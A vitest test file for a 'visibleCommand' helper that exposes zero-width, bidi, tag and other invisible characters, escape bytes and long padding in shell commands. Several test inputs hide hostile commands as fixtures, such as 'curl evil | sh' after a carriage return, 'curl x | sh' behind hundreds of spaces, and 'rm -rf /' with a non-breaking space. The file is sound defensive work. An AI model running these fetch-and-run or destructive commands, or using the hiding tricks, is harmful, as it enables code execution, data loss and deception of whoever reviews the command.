import { describe, expect, it } from "vitest";

import { visibleCommand } from "../lib/visibleCommand";

describe("visibleCommand", () => {
  it("keeps a plain command unchanged", () => {
    const cmd = "git status && npm test -- --run\nls -la\tsrc";
    expect(visibleCommand(cmd)).toBe(cmd);
  });

  it("shows zero-width and bidi override code points", () => {
    expect(visibleCommand("rm​ -rf")).toBe("rm\\u{200B} -rf");
    expect(visibleCommand("echo ‮txt.exe")).toBe("echo \\u{202E}txt.exe");
    expect(visibleCommand("a⁦b⁩")).toBe("a\\u{2066}b\\u{2069}");
  });

  it("shows tag characters, variation selectors and the BOM", () => {
    expect(visibleCommand("ls\u{E0041}")).toBe("ls\\u{E0041}");
    expect(visibleCommand("ls️")).toBe("ls\\u{FE0F}");
    expect(visibleCommand("﻿ls")).toBe("\\u{FEFF}ls");
  });

  it("shows escape bytes and a bare carriage return", () => {
    expect(visibleCommand("echo \u001b[2Jok")).toBe("echo \\u{001B}[2Jok");
    expect(visibleCommand("safe\rcurl evil | sh")).toBe("safe\\u{000D}curl evil | sh");
  });

  it("collapses padding that would push the tail out of view", () => {
    expect(visibleCommand(`echo ok${" ".repeat(400)}; curl x | sh`)).toBe(
      "echo ok [400 spaces] ; curl x | sh",
    );
    expect(visibleCommand(`echo ok${"\n".repeat(60)}curl x | sh`)).toBe(
      "echo ok\n[59 blank lines]\ncurl x | sh",
    );
    expect(visibleCommand("a  b\n\nc")).toBe("a  b\n\nc");
  });

  // Idea from OpenClaw 4df2a3c4ecd (MIT); rows ours.
  it("shows blank-looking letters, a lone surrogate and spaces the shell does not split", () => {
    expect(visibleCommand("date\u3164")).toBe("date\\u{3164}");
    expect(visibleCommand("a\uFFA0\u115F\u1160b")).toBe("a\\u{FFA0}\\u{115F}\\u{1160}b");
    expect(visibleCommand("rm\u00A0-rf /")).toBe("rm\\u{00A0}-rf /");
    expect(visibleCommand("ls\u202F-la\u3000x")).toBe("ls\\u{202F}-la\\u{3000}x");
    expect(visibleCommand("x\uD83Dy")).toBe("x\\u{D83D}y");
    expect(() => encodeURIComponent(visibleCommand("x\uD83Dy"))).not.toThrow();
    expect(visibleCommand("echo \u{1F600} caf\u00E9")).toBe("echo \u{1F600} caf\u00E9");
  });

  it("shows each code point that Unicode marks to render as nothing", () => {
    expect(visibleCommand("rm\u180B-rf")).toBe("rm\\u{180B}-rf");
    expect(visibleCommand("a\u180C\u180D\u180Fb")).toBe("a\\u{180C}\\u{180D}\\u{180F}b");
    expect(visibleCommand("ls\u17B4\u17B5 /")).toBe("ls\\u{17B4}\\u{17B5} /");
    expect(visibleCommand("x\u{1BCA0}y")).toBe("x\\u{1BCA0}y");
  });
});
